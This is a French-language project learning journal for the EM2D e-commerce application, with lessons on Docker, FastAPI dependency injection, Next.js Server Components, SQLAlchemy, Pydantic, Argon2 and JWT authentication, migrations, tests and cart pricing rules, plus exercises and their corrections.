# EM2D Academy

Le journal d'apprentissage du projet (cahier, section 9). Chaque étape livrée ajoute une leçon qui explique **ce qui a été construit, pourquoi, et comment ça marche**, avec des exercices sur le vrai code.

- Les bases du langage Python sont dans [ROADMAP_PYTHON.md](ROADMAP_PYTHON.md).
- Ici, on apprend **le projet** : Docker, l'architecture, les frameworks tels qu'ils sont utilisés dans EM2D.

| Leçon | Étape | Sujet |
|---|---|---|
| [0](#leçon-0--le-socle-technique) | 0 | Docker, configuration, trajet d'une requête, injection de dépendances, Server Components |
| [1](#leçon-1--connexion-catalogue-et-vitrine) | 1 | Modèles SQLAlchemy, schémas Pydantic, mots de passe et JWT, migration écrite à la main, recherche plein texte, tests sur une vraie base, Server Actions, cache de Next.js |
| [2](#leçon-2--panier-et-commandes) | 2 | Ne jamais croire le navigateur, prix figés, fiche client unique, numérotation sans trou sous concurrence, machine à états, points de sauvegarde, panier en cookie, streaming, shadcn/ui |
| [3](#leçon-3--paiements-factures-et-avoirs) | 3 | Paiements, factures et avoirs, PDF avec fpdf2 |
| [4](#leçon-4--achats-stock-et-ventes-au-comptoir) | 4 | Achats, coût moyen, verrous sur le stock, ventes au comptoir |
| [Intermède](#intermède--la-passe-de-design-d-023) | — | Passe de design de la boutique (D-023) |
| [Intermède 2](#intermède-2--changer-de-palette-sans-casser-laccessibilité-d-024) | — | Changer de palette sans casser l'accessibilité (D-024) |
| [5](#leçon-5--devis-dépenses-et-tableau-de-bord-financier) | 5 | Devis, résultat, KPI en SQL, Excel avec pandas, fichiers privés, graphiques |
| [Intermède 3](#intermède-3--des-icônes-cohérentes-avec-lucide-d-026) | — | Icônes Lucide, dictionnaire typé, menu actif (D-026) |
| [6](#leçon-6--mettre-en-ligne-et-protéger-les-données) | 6 | Images de production, HTTPS avec Caddy, surface d'attaque, build sans API, sauvegardes chiffrées et testées, scripts shell, intégration continue |
| [Intermède 4](#intermède-4--un-parcours-dachat-pensé-pour-le-téléphone-d-028) | — | Audit mobile, tri sûr côté API, formulaires GET, boutons porteurs de valeur, IntersectionObserver, frontière client / serveur (D-028) |
| [Intermède 5](#intermède-5--mesurer-laudience-sans-espionner-d-029) | — | Analyse du trafic sans cookie : empreinte salée du jour, sendBeacon, `after()`, entonnoir de conversion en SQL (`bool_or`, `FILTER`, `array_agg`), index BRIN, simulation reproductible (D-029) |
| [Intermède 6](#intermède-6--une-recherche-qui-pardonne-d-030) | — | pg_trgm et trigrammes, fonctions IMMUTABLE indexables, recherche en deux niveaux, seuil choisi sur les données, tri par pertinence (D-030) |
| [Intermède 7](#intermède-7--sécuriser-avant-la-mise-en-ligne-d-031-à-d-034) | — | Audit de sécurité, politique de sécurité du contenu (CSP) et prérendu partiel, défense en profondeur, sessions révocables et rotation des jetons, force brute répartie et mots de passe faibles, double authentification TOTP écrite à la main (D-031 à D-034) |
| [Intermède 8](#intermède-8--fermer-ce-quon-ouvre-traiter-ce-qui-casse-d-035) | — | Java `finally` ↔ Python `try/finally` et `with`, gestionnaires de contexte, hiérarchie des exceptions et attrapes étroites, trois catégories d'erreurs et référence d'incident, `logging`, fichiers liés aux transactions et écriture atomique, course INCR/EXPIRE, PID 1 et `exec`, corps de réponse et délais côté Next.js, `error.digest` et `retry()`, `trap` (D-035) ; §10 bis : lire `error.cause`, `fetchApi` et pannes réseau lisibles (D-037) |
| [Intermède 9](#intermède-9--un-en-tête-et-un-grand-menu-accessibles-d-036) | — | Maquettes dans le navigateur, motif « disclosure » (`aria-expanded`, `useId`, `hidden`), nettoyage de `useEffect`, `<dialog>` et `showModal()`, `<details name>`, `display: contents`, frontière serveur / client, `Promise.all` et `Map`, points de rupture mesurés, tests par rôle (D-036) |
| [Intermède 10](#intermède-10--mettre-à-jour-son-poste-sans-tout-reconstruire-d-038) | — | Image, conteneur, volume ; quand reconstruire, redémarrer ou ne rien faire ; volume anonyme et `-V` ; `git fetch`, `@{u}`, `--ff-only`, `merge-base --is-ancestor` ; banc d'essai et injection de dépendance ; pièges Bash et PowerShell, fins de ligne (D-038) |
| [Intermède 11](#intermède-11--un-guide-dachat-qui-conseille-vraiment-d-039) | — | Modéliser à partir des questions du client (table 1-1, tableau PostgreSQL, `CHECK`), `Literal` et `get_args`, `set` et `@field_serializer`, PATCH à trois états (`model_fields_set`), fonction pure et tri par tuple, formulaire GET en plusieurs étapes, `has-checked:`, ce que le streaming cache sans JavaScript, retirer une question et auditer la sécurité d'une page publique (D-039, D-040) |

---

# Leçon 0 — Le socle technique

**Ce qui a été construit :** quatre services qui démarrent ensemble (site, API, base de données, cache) et une page d'accueil qui affiche l'état de chacun.

**Avant de commencer :** lance le projet et garde-le ouvert pendant la lecture.

```bash
docker compose up --build
```

Ouvre <http://localhost:3000>, puis <http://localhost:8000/docs>.

---

## 0.1 Docker en cinq mots

| Mot | Définition | Dans EM2D |
|---|---|---|
| **Image** | Un modèle figé : système + langage + bibliothèques + code. Comme un fichier d'installation. | `postgres:17-alpine`, ou l'image construite à partir de `backend/Dockerfile` |
| **Conteneur** | Une image en train de tourner. On peut en lancer plusieurs à partir d'une même image. | `em2d-backend-1` |
| **Volume** | Un dossier qui survit à la suppression du conteneur. | `donnees_postgres` : tes données restent après `docker compose down` |
| **Réseau** | Les conteneurs d'un même projet se voient par leur **nom de service**. | le backend joint la base à l'adresse `db:5432`, pas `localhost` |
| **Compose** | Un fichier qui décrit plusieurs conteneurs et les lance ensemble. | `docker-compose.yml` |

### Lire le Dockerfile du backend

```dockerfile
FROM python:3.13-slim                 # 1. on part d'une image officielle avec Python
WORKDIR /app                          # 2. dossier de travail dans le conteneur
COPY requirements.txt requirements-dev.txt ./
RUN pip install --no-cache-dir -r requirements-dev.txt   # 3. dépendances
COPY . .                              # 4. le code
RUN useradd --create-home --uid 1000 em2d
USER em2d                             # 5. on n'est plus root
CMD ["sh", "-c", "alembic upgrade head && uvicorn app.main:app ..."]  # 6. au démarrage
```

**Pourquoi copier `requirements.txt` avant le reste du code ?** Docker construit l'image par couches et garde chaque couche en cache. Si seul ton code change, Docker réutilise la couche « pip install » déjà construite : le build prend 2 secondes au lieu de 2 minutes. Si on copiait tout le code d'abord, la moindre modification relancerait l'installation complète.

### `depends_on` et `healthcheck`

```yaml
backend:
  depends_on:
    db:
      condition: service_healthy
```

Un conteneur **démarré** n'est pas forcément **prêt** : PostgreSQL met quelques secondes à accepter des connexions. Le `healthcheck` de `db` lance `pg_isready` toutes les 5 secondes ; le backend attend que la réponse soit positive. Sans ça, le backend démarrerait trop tôt, la migration Alembic échouerait et il faudrait relancer à la main.

### Commandes à connaître

```bash
docker compose up --build        # construire et démarrer (Ctrl+C pour arrêter)
docker compose up -d             # démarrer en arrière-plan
docker compose ps                # état des services
docker compose logs -f backend   # suivre les logs d'un service
docker compose exec backend bash # ouvrir un terminal DANS le conteneur
docker compose down              # arrêter (les données restent)
docker compose down -v           # arrêter ET effacer les données
```

---

## 0.2 La configuration par variables d'environnement

**Problème :** le backend doit connaître le mot de passe de la base. L'écrire dans le code le publierait sur GitHub (exigence 6.3 violée).

**Solution :** le code lit une **variable d'environnement**, que Docker Compose lui fournit.

```
.env (sur ton PC, jamais commité)
   POSTGRES_PASSWORD=...
        │
        ▼
docker-compose.yml
   DATABASE_URL: postgresql+psycopg://em2d:${POSTGRES_PASSWORD:-em2d_dev}@db:5432/em2d
        │
        ▼
backend/app/core/config.py
   class Settings(BaseSettings):
       database_url: str = ...     <- pydantic-settings lit DATABASE_URL
```

`pydantic-settings` fonctionne comme les modèles Pydantic que tu connais (ROADMAP_PYTHON 7.1), mais il remplit les champs à partir des variables d'environnement. Il les **valide** aussi : `cors_origines: list[str]` exige une vraie liste JSON.

`@lru_cache` sur `get_settings()` garantit que la configuration n'est lue qu'une fois : les appels suivants renvoient le même objet.

---

## 0.3 Le trajet d'une requête

Que se passe-t-il quand tu ouvres <http://localhost:3000> ?

```mermaid
sequenceDiagram
    participant N as Navigateur
    participant F as frontend (Next.js)
    participant B as backend (FastAPI)
    participant P as PostgreSQL
    participant R as Redis
    N->>F: GET /
    F-->>N: HTML de la page + « Vérification en cours… »
    F->>B: GET http://backend:8000/api/sante
    B->>P: SELECT 1
    P-->>B: ok
    B->>R: PING
    R-->>B: PONG
    B-->>F: {"statut": "ok", ...}
    F-->>N: suite du HTML : trois badges « Opérationnel »
```

Points à remarquer :
1. Le navigateur ne parle **qu'au frontend**. C'est le serveur Next.js qui appelle l'API, à l'adresse interne `backend:8000`.
2. La page s'affiche **avant** que l'API ait répondu, grâce à `<Suspense>` (section 0.5).
3. Le frontend n'a **rien calculé** : il affiche ce que l'API dit (principe 7.3-5).

---

## 0.4 L'injection de dépendances de FastAPI

Ouvre `backend/app/modules/systeme/routes.py` :

```python
def get_verifications() -> dict:
    return {"base_de_donnees": verifier_base, "cache": verifier_cache}


@router.get("/sante")
def sante(
    response: Response,
    settings: Annotated[Settings, Depends(get_settings)],
    verifications: Annotated[dict, Depends(get_verifications)],
):
    ...
```

`Depends(get_verifications)` dit à FastAPI : « avant d'appeler `sante`, appelle `get_verifications()` et passe-moi le résultat ». La route ne crée pas elle-même ce dont elle a besoin : on le lui **injecte**.

**Pourquoi c'est utile ? Pour les tests.** Dans `tests/test_systeme.py`, on remplace la dépendance par une fausse :

```python
app.dependency_overrides[get_verifications] = lambda: {"base_de_donnees": en_panne, "cache": ok}
```

On teste ainsi le comportement « base en panne » sans arrêter PostgreSQL. Le même mécanisme servira pour la session de base de données (`Depends(get_db)`) et pour l'utilisateur connecté (`Depends(utilisateur_courant)`, étape 2).

`Annotated[type, Depends(...)]` est la forme recommandée : le type (`Settings`) sert à l'éditeur, `Depends` sert à FastAPI.

---

## 0.5 Server Components et Suspense (Next.js 16)

Ouvre `frontend/src/app/page.tsx`.

- Par défaut, chaque composant React de Next.js est un **Server Component** : il s'exécute sur le serveur et envoie du HTML. Il peut être `async` et attendre une donnée avec `await`.
- `EtatPlateforme` est `async` : elle attend la réponse de l'API.
- `<Suspense fallback={...}>` affiche le texte de remplacement tout de suite, puis le remplace par le vrai contenu quand il arrive. C'est le *streaming*.

Avec *Cache Components* (décision D-008), Next.js **exige** ce `<Suspense>` autour de toute donnée qui change à chaque visite. Le reste de la page (bandeau, domaines) est pré-calculé une fois et servi instantanément.

---

## 0.6 Les jetons de design avec Tailwind CSS v4

Dans `frontend/src/app/globals.css` :

```css
@theme {
  --color-navy: #0b1f3a;
  --color-bleu: #0a4d9c;
  --color-terracotta: #b5401d;
}
```

Tailwind transforme chaque `--color-xxx` en classes : `bg-navy`, `bg-bleu`, `text-navy`, `bg-terracotta`… Les composants n'écrivent jamais une couleur en hexadécimal. La preuve : quand la palette est passée de D-011 à D-014 (inspirée de LDLC), on a ajouté des jetons dans `globals.css` et changé quelques classes dans `page.tsx`, sans toucher à aucune couleur en dur.

### 0.6 bis Analyser la palette d'un site existant (analyse de données)

Pour s'inspirer de LDLC, on n'a pas « pris les couleurs à l'œil » : on a traité la feuille de style comme un **jeu de données**.

```python
import re
from collections import Counter

css = open("style.css", encoding="utf-8").read()
couleurs = re.findall(r"#[0-9a-fA-F]{6}\b|#[0-9a-fA-F]{3}\b", css)   # 1. extraire
frequences = Counter(c.lower() for c in couleurs)                    # 2. compter
for couleur, n in frequences.most_common(10):                        # 3. classer
    print(couleur, n)
```

Puis, pour chaque couleur fréquente, on cherche **où** elle sert (`grep "#0096c8" style.css`) : le sélecteur `.button` ou `body` dit son rôle. Enfin, on mesure le **contraste** avec la formule du WCAG :

```python
def luminance(hexa: str) -> float:
    r, g, b = (int(hexa[i:i + 2], 16) / 255 for i in (1, 3, 5))
    lin = [c / 12.92 if c <= 0.03928 else ((c + 0.055) / 1.055) ** 2.4 for c in (r, g, b)]
    return 0.2126 * lin[0] + 0.7152 * lin[1] + 0.0722 * lin[2]

def contraste(a: str, b: str) -> float:
    clair, fonce = sorted([luminance(a), luminance(b)], reverse=True)
    return (clair + 0.05) / (fonce + 0.05)

print(round(contraste("#ffffff", "#0096c8"), 2))   # 3.39 : trop faible pour du texte
```

C'est la démarche classique : **extraire → compter → interpréter → vérifier**. Résultats complets : DESIGN_SYSTEM.md §1.6.

---

## 0.7 Le bus d'événements

`backend/app/core/events.py` contient trois fonctions et utilise deux notions de ROADMAP_PYTHON : le **décorateur** (6.1) et le **dictionnaire de listes** (`defaultdict`).

```python
@abonner("commande.validee")       # inscrit la fonction dans _abonnes["commande.validee"]
def decrementer_stock(donnees): ...

publier("commande.validee", {"commande_id": 42})   # appelle chaque fonction inscrite
```

Lis les tests dans `tests/test_events.py` : ils décrivent le comportement attendu mieux qu'un long texte. Le dernier test vérifie qu'une erreur dans un abonné **remonte** : c'est ce qui permettra d'annuler une commande dont le stock est insuffisant (décision D-004).

---

## Exercices de la leçon 0

1. **Docker.** Arrête Redis avec `docker compose stop redis`, recharge <http://localhost:3000> et <http://localhost:8000/api/sante>. Quel code HTTP renvoie l'API ? Pourquoi 503 et pas 500 ? Redémarre Redis avec `docker compose start redis`.
2. **Configuration.** Copie `.env.example` en `.env`, change `POSTGRES_PORT` en `5433`, relance avec `docker compose up -d`. Connecte DBeaver à `localhost:5433`. Que se passe-t-il si tu changes aussi `POSTGRES_PASSWORD` sans supprimer le volume ? (Indice : PostgreSQL ne lit le mot de passe qu'à la création de la base.)
3. **FastAPI.** Ajoute dans le module `systeme` une route `GET /api/version` qui renvoie `{"version": "0.1.0", "environnement": "developpement"}` en utilisant `Depends(get_settings)`. Vérifie-la dans `/docs`, puis écris son test.
4. **Événements.** Écris un test qui inscrit deux abonnés à `contact.recu`, publie l'événement et vérifie que les deux ont reçu le même dictionnaire.
5. **Design.** Ajoute un jeton `--color-navy-50: #eef2f7` et utilise-le comme fond d'une carte de domaine. Calcule le contraste du texte Navy sur cette couleur avec un outil en ligne (WebAIM Contrast Checker) : est-il conforme ?
6. **Analyse de données.** Avec le script de la section 0.6 bis, analyse la feuille de style d'un autre site marchand de ton choix (enregistre la page avec « Enregistrer sous » dans ton navigateur). Quelles sont ses 5 couleurs les plus fréquentes ? Laquelle sert aux boutons ? Un texte blanc sur cette couleur passe-t-il le seuil de 4,5:1 ?

<details><summary>Correction de l'exercice 3</summary>

```python
# backend/app/modules/systeme/routes.py
class InfoVersion(BaseModel):
    version: str
    environnement: str


@router.get("/version", response_model=InfoVersion)
def version(settings: Annotated[Settings, Depends(get_settings)]) -> InfoVersion:
    return InfoVersion(version=settings.app_version, environnement=settings.environnement)
```

```python
# backend/tests/test_systeme.py  (ajouter : from app.core.config import get_settings)
def test_version(client):
    reponse = client.get("/api/version")
    assert reponse.status_code == 200
    assert reponse.json()["version"] == get_settings().app_version  # 0.2.0 depuis l'étape 1
```

Lancer les tests : `docker compose exec backend pytest`.
</details>

---

# Leçon 1 — Connexion, catalogue et vitrine

**Ce qui a été construit :**
- **la vitrine** : accueil, boutique avec recherche et filtres par catégorie, fiche produit, formulaire de contact ;
- **le back-office** (`/admin`) : connexion, produits et photos, messages reçus, comptes de l'équipe ;
- **l'API** : trois nouveaux modules, `auth`, `catalogue` et `contact`, avec 70 tests.

**Avant de commencer :**

```bash
docker compose up --build
docker compose exec backend python -m app.modules.auth.creer_admin          # ton compte
docker compose exec backend python -m app.modules.catalogue.donnees_demo    # 10 produits d'exemple
```

Puis ouvre <http://localhost:3000> (la boutique) et <http://localhost:3000/admin> (le back-office).

---

## 1.1 Un module, quatre fichiers

Ouvre `backend/app/modules/catalogue/`. On retrouve le découpage annoncé dans ARCHITECTURE §2.2 :

| Fichier | Question à laquelle il répond | Exemple |
|---|---|---|
| `models.py` | Comment les données sont **rangées** ? | `class Produit(Base)` → table `produits` |
| `schemas.py` | Qu'est-ce qui **entre** et **sort** de l'API ? | `ProduitCreation`, `ProduitResume`, `ProduitAdmin` |
| `service.py` | Quelles sont les **règles** ? | `creer_produit()`, `slugifier()`, `prix_ttc()` |
| `routes.py` | Quelle **URL** déclenche quoi, et pour qui ? | `POST /api/admin/produits` réservé au gestionnaire |

**Pourquoi trois schémas de sortie pour un seul produit ?** `ProduitResume` (liste de la boutique), `ProduitDetail` (fiche) et `ProduitAdmin` (back-office) n'exposent pas les mêmes champs. Le **prix d'achat et la marge** n'existent que dans `ProduitAdmin` : il est impossible de les envoyer par erreur à un visiteur, puisque le schéma public ne les contient pas. Un test le vérifie (`test_boutique_ne_divulgue_pas_le_prix_d_achat`).

---

## 1.2 SQLAlchemy 2 : des classes qui décrivent des tables

```python
class Produit(Base):
    __tablename__ = "produits"

    id: Mapped[int] = mapped_column(BigInteger, primary_key=True)
    prix_vente_ht: Mapped[Decimal] = mapped_column(Numeric(14, 2))
    marque: Mapped[str | None] = mapped_column(Text)        # « | None » = colonne facultative

    categorie: Mapped[Categorie] = relationship(lazy="joined")
    images: Mapped[list["ImageProduit"]] = relationship(lazy="selectin")
```

- `Mapped[...]` donne le **type Python** de la colonne : ton éditeur sait que `produit.prix_vente_ht` est un `Decimal`.
- `relationship` crée un attribut qui suit la clé étrangère : `produit.categorie.nom` fonctionne sans écrire de jointure.

**Le piège des « N+1 requêtes ».** Une page de 20 produits affiche la photo de chacun. Sans précaution, SQLAlchemy ferait 1 requête pour les produits, puis 1 requête par produit pour ses images, soit 21 requêtes. Avec `lazy="selectin"`, il en fait **2** : les produits, puis les images de tous les produits d'un coup (`WHERE produit_id IN (...)`). `lazy="joined"` charge la catégorie dans la même requête que le produit (`JOIN`).

---

## 1.3 Pydantic : la porte d'entrée de l'API

Tout ce qui entre dans l'API passe par un schéma. Si les données ne conviennent pas, FastAPI répond **422** avant même d'exécuter ta fonction.

```python
Reference = Annotated[str, StringConstraints(pattern=r"^[A-Z]{3}-[0-9]{4,}$")]
Montant = Annotated[Decimal, Field(ge=0, max_digits=14, decimal_places=2)]

class ProduitCreation(BaseModel):
    reference: Reference           # « abc-1 » est refusé
    prix_vente_ht: Montant         # « -5 » est refusé
```

`Annotated` attache une règle à un type : on l'écrit **une fois** et on la réutilise partout.

**Un validateur qui transforme.** Dans `contact/schemas.py`, le téléphone est **normalisé** :

```python
@field_validator("telephone")
@classmethod
def valider_telephone(cls, valeur):
    return normaliser_telephone(valeur) if valeur else None   # « 77 123 45 67 » -> « +221771234567 »
```

**PATCH : ne modifier que ce qui est envoyé.** `donnees.model_dump(exclude_unset=True)` ne renvoie que les champs **présents dans la requête**. Envoyer `{"prix_vente_ht": "42000"}` change le prix et rien d'autre.

**Pourquoi les montants sont-ils du texte dans le JSON ?** `"prix_vente_ht": "65000.00"`. Un nombre JavaScript est un nombre à virgule flottante : `0.1 + 0.2` vaut `0.30000000000000004`. Le texte garde la valeur exacte ; seul l'affichage la convertit (`formatPrix`).

---

## 1.4 Mots de passe et jetons JWT

### Hacher n'est pas chiffrer

On ne stocke **jamais** un mot de passe, seulement son **hachage** : une empreinte calculée à sens unique.

```python
>>> hacher_mot_de_passe("mon mot de passe")
'$argon2id$v=19$m=65536,t=3,p=4$...'
```

- Impossible de revenir au mot de passe depuis l'empreinte. Pour vérifier, on recalcule et on compare.
- Argon2 est **lent exprès** (environ 50 ms et 64 Mo de mémoire) : négligeable pour une connexion, mais un pirate qui voudrait essayer des milliards de mots de passe sur une base volée en serait empêché.
- Le même mot de passe donne une empreinte différente à chaque fois (un « sel » aléatoire est inclus) : deux utilisateurs au même mot de passe ne se trahissent pas.

### Un JWT, c'est trois morceaux

```
eyJhbGciOiJIUzI1NiJ9 . eyJzdWIiOiI0MiIsInJvbGUiOiJnZXN0aW9ubmFpcmUiLCJleHAiOjE3...} . 4f9a...
     en-tête                         contenu (lisible par tous !)                   signature
```

Le contenu est simplement encodé en base64, **pas chiffré** : n'importe qui peut le lire. On n'y met donc jamais de secret, seulement l'identifiant, le rôle et la date d'expiration. Ce qui le rend sûr, c'est la **signature**, calculée avec `JWT_CLE` que seul le serveur connaît. Modifie un seul caractère du contenu (`"role": "administrateur"`) et la signature ne correspond plus : jeton refusé (`test_jeton_signe_avec_une_autre_cle_refuse`).

### Une fonction qui fabrique une fonction

```python
def exiger_role(*roles: str):
    autorises = {"administrateur", *roles}

    def verifier(utilisateur = Depends(utilisateur_courant)):
        if utilisateur.role.code not in autorises:
            raise HTTPException(403, "Accès refusé pour ce rôle")
        return utilisateur

    return verifier

Gestionnaire = Annotated[Utilisateur, Depends(exiger_role("gestionnaire"))]
```

`exiger_role("gestionnaire")` renvoie une **nouvelle fonction** `verifier` qui « se souvient » de `autorises` : c'est une **fermeture** (closure). FastAPI l'appelle avant la route. Une route n'a plus qu'à déclarer `auteur: Gestionnaire` pour être protégée, et reçoit l'utilisateur connecté en prime.

---

## 1.5 Une migration écrite à la main

`backend/migrations/versions/0001_etape_1_auth_catalogue_contact.py` contient du SQL. On aurait pu laisser Alembic comparer les modèles à la base (`--autogenerate`), mais il ne voit pas :
- les **déclencheurs** (journal d'audit en ajout seul, `modifie_le` automatique) ;
- les **index sur une expression** (la recherche plein texte) ;
- les **données de départ** (les quatre rôles, les catégories).

**Règle :** une migration déjà appliquée sur une base réelle ne se modifie plus jamais. On en écrit une nouvelle (`0002_...`). Alembic note dans la table `alembic_version` celles qui sont passées.

### La recherche plein texte

```sql
SELECT to_tsvector('francais_sans_accents', 'Câble réseau Cat6 pour routeurs');
-- 'cabl':1 'cat6':3 'reseau':2 'routeur':5
```

Chaque mot est ramené à sa **racine**, sans accent (« pour » disparaît : c'est un mot vide). La recherche « cable routeurs » donne `'cabl' & 'routeur'` : les racines correspondent. Un **index GIN** fait la correspondance sans lire toute la table. Pour le vérifier, on demande son plan à PostgreSQL :

```sql
EXPLAIN SELECT ... WHERE to_tsvector(...) @@ websearch_to_tsquery(...);
--  Bitmap Index Scan on produits_recherche_idx      <- l'index est utilisé
```

C'est ainsi qu'on a découvert un piège : si l'expression de la requête diffère de celle de l'index, **même d'un espace passé en paramètre**, PostgreSQL ne peut pas s'en servir (D-017).

---

## 1.6 Des tests sur une vraie base

`backend/tests/conftest.py` crée une base **`em2d_test`**, lui applique les migrations, puis exécute chaque test dans une transaction **annulée à la fin**.

```python
@pytest.fixture
def db(base_de_test):
    connexion = engine.connect()
    transaction = connexion.begin()
    session = Session(bind=connexion, join_transaction_mode="create_savepoint")
    yield session                 # le test s'exécute ici
    transaction.rollback()        # tout ce qu'il a écrit disparaît
```

Pourquoi pas une base SQLite en mémoire, plus rapide ? Parce qu'elle ne connaît ni les `CHECK` de PostgreSQL, ni les déclencheurs, ni la recherche en français : les tests passeraient alors que le vrai code échouerait.

Les **fixtures** se combinent : `entete("gestionnaire")` crée un compte et renvoie l'en-tête `Authorization` qui va avec. Un test de droits tient en une ligne :

```python
assert client.get("/api/admin/produits", headers=entete("client")).status_code == 403
```

---

## 1.7 Côté Next.js : Server Actions et cache

### Une Server Action

```tsx
// actions.ts
"use server";
export async function envoyerMessage(precedent, formulaire: FormData) { ... }

// formulaire-contact.tsx
"use client";
const [etat, action, enCours] = useActionState(envoyerMessage, {});
<form action={action}> ... </form>
```

La fonction marquée `"use server"` s'exécute **sur le serveur**, même si elle est appelée depuis un formulaire du navigateur. Next.js crée l'URL et l'appel réseau pour toi. Avantages : le formulaire marche même sans JavaScript, et le code serveur (adresse interne de l'API, cookies) n'est jamais envoyé au navigateur.

### Le cache du catalogue

```ts
export async function rechercherProduits(filtres) {
  "use cache";              // résultat gardé et partagé entre visiteurs
  cacheTag("catalogue");    // étiquette
  cacheLife("minutes");     // durée de vie
  return lireJson(`/api/produits?...`);
}
```

Mille visiteurs sur l'accueil donnent **un seul** appel à l'API par minute. Quand un gestionnaire modifie un produit, l'action appelle `updateTag("catalogue")` : le cache est vidé, et le changement apparaît **immédiatement** sur la boutique.

### Le proxy

`frontend/src/proxy.ts` s'exécute **avant** chaque page `/admin`. C'est le seul endroit, avec les Server Actions, où l'on peut écrire un cookie avant l'affichage d'une page : il renouvelle la session expirée (SECURITY_GUIDE §1).

### Une surprise : les pages gardées en mémoire

Avec les Cache Components, Next.js garde les pages déjà visitées **montées mais cachées**, pour que le retour en arrière soit instantané. Les tests de bout en bout trouvaient donc deux titres `<h1>` après une navigation. La solution a été de ne viser que les éléments **visibles**. À retenir : un élément présent dans le DOM n'est pas forcément affiché.

---

## Exercices de la leçon 1

1. **Lire le journal d'audit.** Modifie le prix d'un produit dans le back-office, puis ouvre DBeaver et lance :
   ```sql
   SELECT action, avant, apres, cree_le FROM journal_audit ORDER BY id DESC LIMIT 5;
   ```
   Essaie ensuite `UPDATE journal_audit SET action = 'x';`. Que répond PostgreSQL, et quelle ligne de la migration en est responsable ?
2. **Lire un JWT.** Connecte-toi au back-office, ouvre les outils de développement du navigateur, onglet *Application* → *Cookies*. Pourquoi la colonne *HttpOnly* est-elle cochée ? Copie la partie du milieu du cookie `em2d_acces` et décode-la en Python avec `base64.urlsafe_b64decode(milieu + "==")`. Qu'y trouves-tu ? Qu'est-ce qui n'y est **pas** ?
3. **Une règle métier, de bout en bout.** Ajoute la règle « le prix de vente ne peut pas être inférieur au prix d'achat ». Où l'écrire : schéma, service ou base ? (Indice : une règle qui compare deux champs du même produit, et qui doit aussi valoir pour un PATCH qui ne change qu'un seul des deux.) Écris d'abord le test, vérifie qu'il échoue, puis fais-le passer.
4. **Recherche.** Dans `psql` ou DBeaver, compare `to_tsvector('french', 'Écrans')` et `to_tsvector('francais_sans_accents', 'Écrans')`. Explique la différence.
5. **Analyse de données.** Écris une requête SQL qui donne, par catégorie racine (Informatique, Réseaux…), le nombre de produits publiés et la marge moyenne (`prix_vente_ht - prix_achat_ref`). Indice : une jointure de `categories` sur elle-même (`parent_id`) ou un `coalesce(parent_id, id)`.

<details><summary>Correction de l'exercice 3</summary>

La règle compare deux champs, et un PATCH peut n'en envoyer qu'un : le schéma ne voit donc pas toujours les deux valeurs. Elle va dans le **service**, après application des changements (et pourrait être doublée d'un `CHECK` en base) :

```python
# catalogue/service.py, dans creer_produit et modifier_produit, avant db.commit()
def _verifier_marge(produit: Produit) -> None:
    if produit.prix_vente_ht < produit.prix_achat_ref:
        raise ErreurCatalogue("Le prix de vente est inférieur au prix d'achat")
```

```python
# tests/test_catalogue.py
def test_vente_a_perte_refusee(client, gestionnaire, creer_produit):
    produit = creer_produit()  # achat 30 000, vente 45 000
    reponse = client.patch(
        f"/api/admin/produits/{produit['id']}", headers=gestionnaire, json={"prix_vente_ht": "20000"}
    )
    assert reponse.status_code == 400
```

Attention : dans `modifier_produit`, il faut aussi annuler les changements déjà appliqués à l'objet (`db.rollback()`) avant de lever l'erreur. Sinon, ils pourraient être enregistrés par un `commit` ultérieur.
</details>

<details><summary>Correction de l'exercice 5</summary>

```sql
SELECT racine.nom                                   AS rayon,
       count(*)                                     AS produits_publies,
       round(avg(p.prix_vente_ht - p.prix_achat_ref)) AS marge_moyenne_fcfa
FROM produits p
JOIN categories c      ON c.id = p.categorie_id
JOIN categories racine ON racine.id = coalesce(c.parent_id, c.id)
WHERE p.publie AND p.actif
GROUP BY racine.nom
ORDER BY marge_moyenne_fcfa DESC;
```
</details>

---

# Leçon 2 — Panier et commandes

**Ce qui a été construit :** un visiteur remplit un panier, choisit sa zone de livraison et commande, avec ou sans compte. Il suit sa commande par un lien. L'équipe la confirme, la prépare, la livre depuis le back-office, et retrouve chaque client sur une fiche unique.

```bash
docker compose up --build
docker compose exec backend alembic upgrade head                            # migration 0002
docker compose exec backend python -m app.modules.catalogue.donnees_demo    # + 3 zones d'exemple
```

Fais une commande sur <http://localhost:3000>, puis retrouve-la dans <http://localhost:3000/admin/commandes>.

---

## 2.1 Ne jamais croire le navigateur

Le panier est rangé dans un cookie. Or **le visiteur peut modifier ses cookies** (outils de développement, onglet *Application*). Si le cookie contenait `{"produit": 12, "prix": 395000}`, n'importe qui pourrait écrire `"prix": 1`.

D'où la règle : le cookie ne contient que `[[12, 2], [7, 1]]` (id, quantité). Le prix vient **toujours** de la base, recalculé par l'API :

```python
# commandes/service.py
total_ht = arrondir(produit.prix_vente_ht * quantite)   # prix lu en base, pas envoyé par le client
```

Et même ces ids et quantités sont vérifiés deux fois : par Next.js en lisant le cookie (`lirePanier` ignore ce qui n'est pas une paire d'entiers positifs), puis par Pydantic (`quantite: int = Field(ge=1, le=99)`). Le test e2e met `[[id, 5000], ["x", 1], [-3, 2]]` dans le cookie : le panier affiche 99 articles, sans erreur.

> **À retenir :** tout ce qui vient du navigateur (formulaire, cookie, URL, en-tête) est une **proposition**. Le serveur décide.

---

## 2.2 Figer les prix au moment de la commande

Une ligne de commande **copie** le nom, le prix de vente et le prix d'achat du produit :

```python
LigneCommande(
    libelle=ligne.nom,
    prix_unitaire_ht=ligne.prix_unitaire_ht,
    cout_unitaire=produits[ligne.produit_id].prix_achat_ref,   # pour la marge exacte
    ...
)
```

Pourquoi ne pas simplement garder `produit_id` et relire le prix ? Parce que le prix changera. La commande de janvier doit garder le prix de janvier : sinon la facture, le chiffre d'affaires et la marge du mois de janvier changeraient en juillet. C'est une règle de base en **analyse de données** : un fait passé ne se recalcule pas avec les valeurs d'aujourd'hui. Le test `test_prix_copie_dans_la_commande` le vérifie.

---

## 2.3 La fiche client unique, et ce qu'un inconnu n'a pas le droit de faire

Une même personne peut commander sans compte, puis créer un compte, puis appeler le magasin. Si chaque fois créait une ligne dans `clients`, l'analyse « combien de clients fidèles ? » serait fausse. Donc on **déduplique** : e-mail d'abord, téléphone ensuite (normalisé en `+221…` par `core/telephone.py`, sinon « 77 123 45 67 » et « 771234567 » seraient deux personnes).

